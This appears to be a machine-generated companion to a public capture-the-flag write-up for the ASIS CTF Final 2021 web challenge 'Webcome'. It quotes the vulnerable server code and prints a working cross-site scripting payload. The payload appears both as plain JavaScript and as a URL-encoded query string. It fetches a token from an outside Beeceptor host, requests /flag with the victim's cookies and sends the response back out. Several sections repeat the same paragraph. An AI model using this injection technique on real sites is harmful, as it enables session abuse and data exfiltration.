# Webcome

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CEDE62C62EC1D005`
> Repository: titansarus/ASIS-CTF-Final-2021
> Original path: Webcome/Readme.md
> Source: https://github.com/titansarus/ASIS-CTF-Final-2021/blob/b2757abd7447a3bc8e5c073c31cf9bfbaeb59d19/Webcome/Readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** ASIS CTF Final 2021
**Difficulty:** 

## Description

Welcome! I made a website. Download the source code from here.

## Concept

Welcome! I made a website. Download the source code from here.

## Objective

Reproduce the documented solution for Webcome and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Writeup
- Writeup (command 2)
- Failed Attempts
- Failed Attempts (command 2)

## Tools

file

## Phases

### analysis: Writeup

In this challenge, the goal is to visit /flag route with a secret cookie after solving a captcha. The website also has a /report path, which you can make the server visit a website in the backend. Analyzing the code, we encountered some interesting parts in the homepage code:

```javascript
app.get('/',(req,res)=>{
	var msg = req.query.msg
	if(!msg) msg = `Yo you want the flag? solve the captcha and click submit.\\nbtw you can't have the flag if you don't have the secret cookie!`
	msg = msg.toString().toLowerCase().replace(/\'/g,'\\\'').replace('/script','\\/script')
	res.send(indexHtml.replace('$MSG$',msg))
})
```

### analysis: Writeup (command 2)

In this challenge, the goal is to visit /flag route with a secret cookie after solving a captcha. The website also has a /report path, which you can make the server visit a website in the backend. Analyzing the code, we encountered some interesting parts in the homepage code:

Documented artifact:

    msg.innerText = '$MSG$';

### analysis: Failed Attempts

1. First, we tried to somehow gain access to the secret cookie, which is set with the following code: Especially, httpOnly prevents JavaScript from accessing this token, and hence, we cannot use simple document.cookie XSS. 1. We encountered this line in the code:

```javascript
await page.setCookie({
		name: 'secret_token',
		value: secretToken,
		domain: challDomain,
		httpOnly: true,
		secret: <REDACTED_SECRET>,
		sameSite: 'Lax'
	})
```

### analysis: Failed Attempts (command 2)

1. First, we tried to somehow gain access to the secret cookie, which is set with the following code: Especially, httpOnly prevents JavaScript from accessing this token, and hence, we cannot use simple document.cookie XSS. 1. We encountered this line in the code:

```javascript
app.use(bodyParser.urlencoded({ extended: true }));
```

### exploitation: Bypassing ReCaptcha

We first tried to reconstruct the captcha on our end by getting its required parameters from the backend server. After some investigation it turned out to be too advanced so we dumped the idea. Our final workaround was to solve a captcha on our end and capture its g-recaptcha-response before reaching the server and send it to our script, hoping it would work, which it turned out to do :)) The script that we used was the following: 1. Gets the g-recaptcha-response from an endpoint that we created

```javascript
headers = {method: "GET"};
let data = "g-recaptcha-response=";
fetch(url = `https://larmol.free.beeceptor.com/`, headers = headers).then(async response => {
    let t = await response.text();
    data = data.concat(t);
    headers = {
        method: "POST",
        body: data,
        headers: {"Content-Type": "application/x-www-form-urlencoded"},
        credentials: "include"
    };
    fetch(url = `http://{target_ip}:5000/flag`, headers).then(async response => {
        headers = {method: "GET"};
        let t = await response.text();
        fetch(url = `https://larmol.free.beeceptor.com/${t}`, headers)
    });
});
```

### exploitation: Bypassing ReCaptcha (command 2)

We first tried to reconstruct the captcha on our end by getting its required parameters from the backend server. After some investigation it turned out to be too advanced so we dumped the idea. Our final workaround was to solve a captcha on our end and capture its g-recaptcha-response before reaching the server and send it to our script, hoping it would work, which it turned out to do :)) The script that we used was the following: 1. Gets the g-recaptcha-response from an endpoint that we created

Documented artifact:
http://{target_ip}:5000/?msg=%5C';headers=%7Bmethod:%22GET%22%7D;let%20data%20=%20%22g-recaptcha-response=%22;fetch(url=%60https://larmol.free.beeceptor.com/%60,%20headers=headers).then(async%20response%20=%3E%20%7Blet%20t=await%20response.text();data%20=%20data.concat(t);headers%20=%20%7Bmethod:%22POST%22,body:%20data,headers:%20%7B%22Content-Type%22:%20%22application/x-www-form-urlencoded%22%7D,credentials:%20%22include%22%7D;fetch(url=%60http://{target_ip}:5000/flag%60,%20headers).then(async%20response%20=%3E%20%7Bheaders=%7Bmethod:%22GET%22%7D;let%20t%20=%20await%20response.text();fetch(url=%60https://larmol.free.beeceptor.com/$%7Bt%7D%60,%20headers)%7D);%7D);//

### exploitation: Bypassing ReCaptcha (command 3)

We first tried to reconstruct the captcha on our end by getting its required parameters from the backend server. After some investigation it turned out to be too advanced so we dumped the idea. Our final workaround was to solve a captcha on our end and capture its g-recaptcha-response before reaching the server and send it to our script, hoping it would work, which it turned out to do :)) The script that we used was the following: 1. Gets the g-recaptcha-response from an endpoint that we created

Documented artifact:
<REDACTED_FLAG>

## Failed Approaches / Negative Results

- 1. First, we tried to somehow gain access to the secret cookie, which is set with the following code: Especially, httpOnly prevents JavaScript from accessing this token, and hence, we cannot use simple document.cookie XSS. 1. We encountered this line in the code:

## Source

- Repository: `titansarus/ASIS-CTF-Final-2021`
- Path: `Webcome/Readme.md`
- Commit: `b2757abd7447a3bc8e5c073c31cf9bfbaeb59d19`
- URL: https://github.com/titansarus/ASIS-CTF-Final-2021/blob/b2757abd7447a3bc8e5c073c31cf9bfbaeb59d19/Webcome/Readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
